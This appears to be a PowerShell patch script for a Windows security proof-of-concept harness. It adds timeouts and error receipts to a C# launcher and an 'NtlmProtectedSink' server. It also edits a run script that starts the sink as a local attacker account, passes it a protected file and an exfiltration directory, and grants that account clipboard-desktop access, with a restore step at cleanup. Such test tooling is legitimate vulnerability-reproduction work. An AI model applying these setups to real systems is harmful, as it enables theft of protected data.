[CmdletBinding()]
param(
  [Parameter(Mandatory=$true)][string]$RunPath
)

$ErrorActionPreference = 'Stop'
$RunPath = [IO.Path]::GetFullPath($RunPath)
$payloadRoot = Split-Path -Parent $RunPath
$runText = (Get-Content -LiteralPath $RunPath -Raw).Replace("`r`n","`n")

$desktopHelperSource = Join-Path $PSScriptRoot 'grant-wpf-clipboard-desktop.ps1'
$desktopHelperTarget = Join-Path $payloadRoot 'grant-wpf-clipboard-desktop.ps1'
Copy-Item -LiteralPath $desktopHelperSource -Destination $desktopHelperTarget -Force

$programPath = Join-Path $payloadRoot 'Program.cs'
$programSource = (Get-Content -LiteralPath $programPath -Raw).Replace("`r`n","`n")
$userWaitAnchor = @(
  '        bool wait = bool.Parse(Require(args, "--wait"));'
  '        string exe = Path.GetFullPath(Require(args, "--exe"));'
) -join "`n"
$userWaitReplacement = @(
  '        bool wait = bool.Parse(Require(args, "--wait"));'
  '        int timeoutSeconds = int.Parse(Option(args, "--timeout-seconds") ?? "30", System.Globalization.CultureInfo.InvariantCulture);'
  '        if (timeoutSeconds < 1 || timeoutSeconds > 300) throw new ArgumentOutOfRangeException(nameof(timeoutSeconds));'
  '        string exe = Path.GetFullPath(Require(args, "--exe"));'
) -join "`n"
if (-not $programSource.Contains($userWaitAnchor)) { throw 'user-launch timeout parse anchor missing' }
$programSource = $programSource.Replace($userWaitAnchor,$userWaitReplacement)

$userWaitBlock = @(
  '            if (!wait) return 0;'
  '            uint result = WaitForSingleObject(processInfo.hProcess, Infinite);'
  '            if (result != 0) throw new Win32Exception("WaitForSingleObject returned " + result);'
  '            if (!GetExitCodeProcess(processInfo.hProcess, out uint exitCode))'
  '                throw new Win32Exception(Marshal.GetLastWin32Error(), "GetExitCodeProcess");'
  '            return unchecked((int)exitCode);'
) -join "`n"
$userWaitReplacementBlock = @(
  '            if (!wait) return 0;'
  '            uint result = WaitForSingleObject(processInfo.hProcess, checked((uint)timeoutSeconds * 1000U));'
  '            if (result == 0x00000102U)'
  '            {'
  '                TerminateProcess(processInfo.hProcess, 124);'
  '                File.WriteAllText(receipt + ".timeout.txt", $"timeout_seconds={timeoutSeconds}{Environment.NewLine}", new UTF8Encoding(false));'
  '                return 124;'
  '            }'
  '            if (result != 0) throw new Win32Exception("WaitForSingleObject returned " + result);'
  '            if (!GetExitCodeProcess(processInfo.hProcess, out uint exitCode))'
  '                throw new Win32Exception(Marshal.GetLastWin32Error(), "GetExitCodeProcess");'
  '            return unchecked((int)exitCode);'
) -join "`n"
if (-not $programSource.Contains($userWaitBlock)) { throw 'user-launch wait block anchor missing' }
$programSource = $programSource.Replace($userWaitBlock,$userWaitReplacementBlock)

$terminateAnchor = @(
  '    [DllImport("kernel32.dll", SetLastError = true)]'
  '    private static extern bool GetExitCodeProcess(IntPtr process, out uint exitCode);'
) -join "`n"
$terminateReplacement = @(
  '    [DllImport("kernel32.dll", SetLastError = true)]'
  '    private static extern bool GetExitCodeProcess(IntPtr process, out uint exitCode);'
  ''
  '    [DllImport("kernel32.dll", SetLastError = true)]'
  '    private static extern bool TerminateProcess(IntPtr process, uint exitCode);'
) -join "`n"
if (-not $programSource.Contains($terminateAnchor)) { throw 'TerminateProcess insertion anchor missing' }
$programSource = $programSource.Replace($terminateAnchor,$terminateReplacement)
Set-Content -LiteralPath $programPath -Value $programSource -Encoding utf8NoBOM

$sinkSourcePath = Join-Path $payloadRoot 'NtlmProtectedSink.cs'
$sinkSource = (Get-Content -LiteralPath $sinkSourcePath -Raw).Replace("`r`n","`n")
$mainAnchor = @(
  '    private static int Main(string[] args)'
  '    {'
  '        try'
  '        {'
) -join "`n"
$mainReplacement = @(
  '    private static int Main(string[] args)'
  '    {'
  '        string? fatalPath = null;'
  '        for (int index = 0; index + 1 < args.Length; index++)'
  '        {'
  '            if (string.Equals(args[index], "--fatal", StringComparison.OrdinalIgnoreCase))'
  '            {'
  '                fatalPath = Path.GetFullPath(args[index + 1]);'
  '                break;'
  '            }'
  '        }'
  '        try'
  '        {'
) -join "`n"
if (-not $sinkSource.Contains($mainAnchor)) { throw 'sink Main patch anchor missing' }
$sinkSource = $sinkSource.Replace($mainAnchor,$mainReplacement)

$oldCatch = @(
  '        catch (Exception ex)'
  '        {'
  '            Console.Error.WriteLine(ex);'
  '            return 1;'
  '        }'
) -join "`n"
$newCatch = @(
  '        catch (Exception ex)'
  '        {'
  '            Console.Error.WriteLine(ex);'
  '            if (!string.IsNullOrWhiteSpace(fatalPath))'
  '            {'
  '                try'
  '                {'
  '                    Directory.CreateDirectory(Path.GetDirectoryName(fatalPath)!);'
  '                    File.WriteAllText(fatalPath, ex.ToString() + Environment.NewLine, new UTF8Encoding(false));'
  '                }'
  '                catch { }'
  '            }'
  '            return 1;'
  '        }'
) -join "`n"
if (-not $sinkSource.Contains($oldCatch)) { throw 'sink fatal-receipt patch anchor missing' }
$sinkSource = $sinkSource.Replace($oldCatch,$newCatch)
Set-Content -LiteralPath $sinkSourcePath -Value $sinkSource -Encoding utf8NoBOM

$attackerSidAnchor = "  `$attackerSid=([Security.Principal.NTAccount]`$attackerAccount).Translate([Security.Principal.SecurityIdentifier]).Value"
$attackerSidReplacement = @(
  $attackerSidAnchor
  "  `$desktopHelper=Join-Path `$root 'grant-wpf-clipboard-desktop.ps1'"
  "  `$desktopReceipt=Join-Path `$evidence 'desktop-acl-receipt.json'"
  "  & `$desktopHelper -Action Grant -Sid `$attackerSid -ReceiptPath `$desktopReceipt | Set-Content (Join-Path `$evidence 'desktop-acl-grant.json') -Encoding utf8NoBOM"
  "  if(`$LASTEXITCODE -ne 0){ throw 'minimal clipboard desktop ACL grant failed' }"
) -join "`n"
if (-not $runText.Contains($attackerSidAnchor)) { throw 'attacker SID desktop grant anchor missing' }
$runText = $runText.Replace($attackerSidAnchor,$attackerSidReplacement)

$oldServer = @(
  "  `$harness=Join-Path `$shared 'Harness\Harness.exe'"
  "  `$sink=Join-Path `$shared 'NtlmProtectedSink\NtlmProtectedSink.exe'"
  "  `$ready=Join-Path `$shared 'server-ready.json'"
  "  `$serverLog=Join-Path `$shared 'server-requests.jsonl'"
  "  & `$harness user-launch --user `$attacker --domain `$env:COMPUTERNAME --password `$password --receipt `$serverLaunch --wait false --exe `$sink -- --prefix `$prefix --protected `$protectedFile --protected-sha256 `$secretHash --cursor `$cursor --ready `$ready --log `$serverLog --exfil-dir `$exfil"
  "  if(`$LASTEXITCODE -ne 0){ throw 'attacker server launch failed' }"
  "  Wait-File `$ready 20"
  "  Copy-Item `$ready (Join-Path `$evidence 'server-ready.json')"
) -join "`n"

$newServer = @(
  "  `$harness=Join-Path `$shared 'Harness\Harness.exe'"
  "  `$sink=Join-Path `$shared 'NtlmProtectedSink\NtlmProtectedSink.exe'"
  "  `$ready=Join-Path `$shared 'server-ready.json'"
  "  `$serverLog=Join-Path `$shared 'server-requests.jsonl'"
  "  `$serverFatal=Join-Path `$shared 'server-fatal.txt'"
  "  `$identityOut=Join-Path `$shared 'attacker-identity.json'"
  "  & `$harness user-launch --user `$attacker --domain `$env:COMPUTERNAME --password `$password --receipt (Join-Path `$evidence 'attacker-identity-launch.json') --wait true --exe `$harness -- identity --out `$identityOut"
  "  if(`$LASTEXITCODE -ne 0){ throw 'attacker apphost identity preflight failed' }"
  "  Copy-Item `$identityOut (Join-Path `$evidence 'attacker-identity.json')"
  "  `$identityReceipt=Get-Content `$identityOut -Raw | ConvertFrom-Json"
  "  if(`$identityReceipt.sid -ne `$attackerSid){ throw 'attacker apphost identity SID mismatch' }"
  "  & `$harness user-launch --user `$attacker --domain `$env:COMPUTERNAME --password `$password --receipt `$serverLaunch --wait false --exe `$sink -- --prefix `$prefix --protected `$protectedFile --protected-sha256 `$secretHash --cursor `$cursor --ready `$ready --log `$serverLog --exfil-dir `$exfil --fatal `$serverFatal"
  "  if(`$LASTEXITCODE -ne 0){ throw 'attacker server launch failed' }"
  "  `$serverDeadline=[DateTime]::UtcNow.AddSeconds(20)"
  "  while(-not(Test-Path `$ready) -and [DateTime]::UtcNow -lt `$serverDeadline){ Start-Sleep -Milliseconds 250 }"
  "  if(-not(Test-Path `$ready)){"
  "    if(Test-Path `$serverFatal){ Copy-Item `$serverFatal `$evidence -Force }"
  "    throw 'attacker server did not become ready; fatal receipt preserved when available'"
  "  }"
  "  Copy-Item `$ready (Join-Path `$evidence 'server-ready.json')"
) -join "`n"

if (-not $runText.Contains($oldServer)) { throw 'attacker server launch patch anchor missing' }
$runText = $runText.Replace($oldServer,$newServer)
$runText = $runText.Replace('--wait true --exe','--wait true --timeout-seconds 30 --exe')
$runText = $runText.Replace('--wait false --exe','--wait false --timeout-seconds 30 --exe')

$cleanupAnchor = "  if(`$attacker){ Remove-LocalUser -Name `$attacker -ErrorAction SilentlyContinue; 'Remove-LocalUser attempted' | Set-Content (Join-Path `$evidence 'net-user-delete.txt') }"
$cleanupReplacement = @(
  "  if(`$desktopReceipt -and (Test-Path `$desktopReceipt)){"
  "    & `$desktopHelper -Action Restore -ReceiptPath `$desktopReceipt | Set-Content (Join-Path `$evidence 'desktop-acl-restore.json') -Encoding utf8NoBOM"
  "    if(`$LASTEXITCODE -ne 0){ throw 'clipboard desktop ACL restore failed' }"
  "  }"
  $cleanupAnchor
) -join "`n"
if (-not $runText.Contains($cleanupAnchor)) { throw 'desktop ACL restore anchor missing' }
$runText = $runText.Replace($cleanupAnchor,$cleanupReplacement)

Set-Content -LiteralPath $RunPath -Value $runText -Encoding utf8NoBOM
